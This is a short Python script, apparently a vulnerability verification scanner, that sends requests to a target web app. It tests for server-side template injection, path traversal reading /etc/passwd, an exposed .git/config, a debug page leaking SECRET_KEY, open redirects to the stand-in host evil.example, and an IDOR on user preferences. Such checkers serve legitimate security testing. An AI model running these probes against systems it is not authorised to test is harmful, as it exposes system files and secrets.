import sys, uuid
from urllib.parse import quote, urlparse
import requests

B = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8000"
P = str(73 * 1357)          # 99061 — improbable marker
SS = "{{73*1357}}"
EV = "https://evil.example/pwn"
T = 10


def g(url, **k):
    try:
        return requests.get(url, timeout=T, **k)
    except Exception:
        return None


def pst(url, **k):
    try:
        return requests.post(url, timeout=T, **k)
    except Exception:
        return None


def V(r, hit, safe=(200,)):
    if r is None:
        return "INCONCLUSIVE"
    if hit:
        return "CONFIRMED"
    return "REFUTED" if r.status_code in safe else "INCONCLUSIVE"


def ssti_preview():
    r = pst(f"{B}/preview", data={"content": SS, "render_mode": "template"})
    return "SSTI (Preview)", V(r, r is not None and P in r.text)


def ssti_404():
    r = g(f"{B}/x-{uuid.uuid4().hex[:6]}?message={quote(SS)}")
    return "SSTI (404)", V(r, r is not None and P in r.text, (200, 404))


def admin_logs():
    r = g(f"{B}/admin/logs?file=../../etc/passwd")
    return "Path Traversal (Admin Logs)", V(r, r is not None and "root:x:0:0" in r.text)


def git():
    r = g(f"{B}/.git/config")
    hit = r is not None and r.status_code == 200 and "repositoryformatversion" in r.text
    return "Sensitive Data (Git)", V(r, hit, (200, 403, 404))


def debug():
    r = g(f"{B}/admin/debug")
    hit = r is not None and r.status_code == 200 and "SECRET_KEY" in r.text
    return "Sensitive Data (Debug)", V(r, hit, (200, 401, 403, 404))


def redir(path, param, extra=""):
    r = g(f"{B}{path}?{param}={quote(EV, safe='')}{extra}", allow_redirects=False)
    hit = (r is not None and r.status_code in (301, 302, 303, 307, 308)
           and urlparse(r.headers.get("Location", "")).netloc == "evil.example")
    return V(r, hit, (200, 301, 302, 303, 307, 308))


def open_link():
    return "Open Redirect (Link)", redir("/redirect", "url")


def open_oauth():
    return "Open Redirect (OAuth)", redir("/oauth/callback", "redirect_uri", "&code=test")


def idor():
    r = g(f"{B}/api/user/181/preferences")
    hit = (r is not None and r.status_code == 200
           and any(m in r.text.lower() for m in ("api_key", "secret", "email")))
    return "IDOR (Preferences)", V(r, hit, (200, 401, 403, 404))


CHECKS = [ssti_preview, ssti_404, admin_logs, git, debug, open_link, open_oauth, idor]

if __name__ == "__main__":
    c = 0
    for fn in CHECKS:
        name, v = fn()
        print(f"{v:13} {name}")
        c += (v == "CONFIRMED")
    print(f"\nCONFIRMED {c}/{len(CHECKS)}")
